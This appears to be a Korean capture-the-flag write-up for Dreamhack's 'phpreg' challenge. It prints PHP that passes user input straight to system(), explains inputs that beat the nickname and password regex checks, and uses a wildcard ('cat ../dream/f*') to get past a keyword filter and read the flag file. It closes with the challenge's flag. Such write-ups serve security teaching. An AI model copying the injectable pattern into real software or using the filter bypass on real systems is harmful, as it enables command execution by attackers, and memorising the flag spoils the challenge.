# phpreg

| 항목 | 내용 |
| --- | --- |
| 플랫폼 | Dreamhack |
| 문제 링크 | [phpreg](https://dreamhack.io/wargame/challenges/873) |
| 난이도 | B4 |

## 문제

php로 작성된 페이지입니다.

알맞은 Nickname과 Password를 입력하면 Step 2로 넘어갈 수 있습니다.

Step 2에서 system() 함수를 이용하여 플래그를 획득하세요.

플래그는 ../dream/flag.txt에 위치합니다.

플래그의 형식은 DH{...} 입니다.

## 초기 분석

`index.php`는 다음과 같다.

```php
<html>
<head>
...
</head>
<body>
    <!-- Fixed navbar -->
    <nav class="navbar navbar-default navbar-fixed-top">
      <div class="container">
        <div class="navbar-header">
          <a class="navbar-brand" href="/">PHPreg</a>
        </div>
        <div id="navbar">
          <ul class="nav navbar-nav">
            <li><a href="/">Step 1</a></li>
            <li><a href="/step2.php">Step 2</a></li>
          </ul>
        </div><!--/.nav-collapse -->
      </div>
    </nav><br/><br/><br/>
    <div class="container">
      <div class="box">
        <h4>Step 1 : Open the door & Go to Step 2 !!</h4>
        <div class="door"><div class="door_cir"></div></div>
        <p>
          <form method="post" action="/step2.php">
              <input type="text" placeholder="Nickname" name="input1">
              <input type="text" placeholder="Password" name="input2">
              <input type="submit" value="제출">
          </form>
        </p>
      </div>
    </div> 

    ...
</body>
</html>
```

`step2.php`는 다음과 같다.

```php
<html>
<head>
...
</head>
<body>
  <!-- Fixed navbar -->
  <nav class="navbar navbar-default navbar-fixed-top">
    <div class="container">
      <div class="navbar-header">
        <a class="navbar-brand" href="/">PHPreg</a>
      </div>
      <div id="navbar">
        <ul class="nav navbar-nav">
          <li><a href="/">Step 1</a></li>
          <li><a href="/step2.php">Step 2</a></li>
        </ul>
      </div><!--/.nav-collapse -->
    </div>
  </nav><br/><br/><br/>
  <div class="container">
    <div class="box">
      <!-- PHP code -->
      <?php
          // POST request
          if ($_SERVER["REQUEST_METHOD"] == "POST") {
            $input_name = $_POST["input1"] ? $_POST["input1"] : "";
            $input_pw = $_POST["input2"] ? $_POST["input2"] : "";

            // pw filtering
            if (preg_match("/[a-zA-Z]/", $input_pw)) {
              echo "alphabet in the pw :(";
            }
            else{
              $name = preg_replace("/nyang/i", "", $input_name);
              $pw = preg_replace("/\d*\@\d{2,3}(31)+[^0-8\"]\!/", "d4y0r50ng", $input_pw);
              
              if ($name === "dnyang0310" && $pw === "d4y0r50ng+1+13") {
                echo '<h4>Step 2 : Almost done...</h4><div class="door_box"><div class="door_black"></div><div class="door"><div class="door_cir"></div></div></div>';

                $cmd = $_POST["cmd"] ? $_POST["cmd"] : "";

                if ($cmd === "") {
                  echo '
                        <p><form method="post" action="/step2.php">
                            <input type="hidden" name="input1" value="'.$input_name.'">
                            <input type="hidden" name="input2" value="'.$input_pw.'">
                            <input type="text" placeholder="Command" name="cmd">
                            <input type="submit" value="제출"><br/><br/>
                        </form></p>
                  ';
                }
                // cmd filtering
                else if (preg_match("/flag/i", $cmd)) {
                  echo "<pre>Error!</pre>";
                }
                else{
                  echo "<pre>--Output--\n";
                  system($cmd);
                  echo "</pre>";
                }
              }
              else{
                echo "Wrong nickname or pw";
              }
            }
          }
          // GET request
          else{
            echo "Not GET request";
          }
      ?>
    </div>
  </div>

  ...
</body>
</html>
```

VM에 접속하면 아래와 같은 페이지가 나온다.

<img src="1.png">

아무 문자열을 입력하면, 다음과 같이 조건 관련된 메시지가 나온다.

<img src="2.png">

## 풀이 과정

주어진 코드에서 핵심 부분은 아래와 같다.

```php
            // pw filtering
            if (preg_match("/[a-zA-Z]/", $input_pw)) {
              echo "alphabet in the pw :(";
            }
            else{
              $name = preg_replace("/nyang/i", "", $input_name);
              $pw = preg_replace("/\d*\@\d{2,3}(31)+[^0-8\"]\!/", "d4y0r50ng", $input_pw);
              
              if ($name === "dnyang0310" && $pw === "d4y0r50ng+1+13") {
                echo '<h4>Step 2 : Almost done...</h4><div class="door_box"><div class="door_black"></div><div class="door"><div class="door_cir"></div></div></div>';

                $cmd = $_POST["cmd"] ? $_POST["cmd"] : "";

                if ($cmd === "") {
                  echo '
                        <p><form method="post" action="/step2.php">
                            <input type="hidden" name="input1" value="'.$input_name.'">
                            <input type="hidden" name="input2" value="'.$input_pw.'">
                            <input type="text" placeholder="Command" name="cmd">
                            <input type="submit" value="제출"><br/><br/>
                        </form></p>
                  ';
                }
                // cmd filtering
                else if (preg_match("/flag/i", $cmd)) {
                  echo "<pre>Error!</pre>";
                }
                else{
                  echo "<pre>--Output--\n";
                  system($cmd);
                  echo "</pre>";
                }
              }
              else{
                echo "Wrong nickname or pw";
              }
```

- Step 1
    - `Password`에 알파벳이 있으면 거부
    - `Nickname`에서 `nyang`라는 문자열을 한 번 검사하여 제거한 결과가 `dnyang0310`이면 통과
    - `Password`는 `/\d*\@\d{2,3}(31)+[^0-8\"]\!/`를 `d4y0r50ng`로 치환한 결과가 `d4y0r50ng+1+13` 이면 통과
- Step 2
    - `Command`에 `flag`라는 문자열이 있으면 거부

### Step 1

**`Nickname`에서 `nyang`라는 문자열을 한 번 검사하여 제거한 결과가 `dnyang0310`이면 통과** 를 만족하려면 `nyang`를 없앴을 때, `dnyang0310`이 나오게 해야 한다.

```plaintext
dnnyangyang0310
```

**Password 는 `/\d*\@\d{2,3}(31)+[^0-8\"]\!/`를 `d4y0r50ng`로 치환한 결과가 `d4y0r50ng+1+13`이면 통과** 를 만족하려면 정규표현식을 해석해야 한다.

`/\d*\@\d{2,3}(31)+[^0-8\"]\!/`를 하나식 분해하면 다음과 같다 (아래 이미지는 https://regexper.com/ 에서 확인).

- `\d*` : 숫자 0개 이상 존재
- `\@` : 문자 @ 존재
- `\d{2.3}` : 숫자 2 ~ 3개 존재
- `(31)+` : 문자열 "31" 1개 이상 존재
- `[^0-8\"]` : 0 ~ 8 제외한 문자 존재
- `\!` : 문자 ! 존재

<img src="3.png">

위의 조건들을 만족하는 `Password`의 예시는 다음과 같다.

```plaintext
1@123319!+1+13
```

올바른 예시의 `Nickname`, `Password`를 입력하면 아래와 같이 Step 2로 넘어간다.

<img src="4.png">

### Step 2

문제에서 플래그가 `../dream/flag,txt`에 있다고 하였으므로 `../dream` 에 어떤 파일들이 있는지, 와일드카드를 사용하여 `flag` 필터를 우회할 수 있는지 알아야 한다.

```bash
ls ../dream
```

<img src="5.png">

`../dream`에 `flag.txt` 밖에 없으므로, `flag`를 직접 입력하지 않고 와일드카드를 통해 `flag.txt`를 읽을 수 있다.

```bash
cat ../dream/f*
```

<img src="6.png">

따라서 정답은 **DH{ad866c64dabaf30136e22d3de2980d24c4da617b9d706f81d10a1bc97d0ab6f6}** 이다.
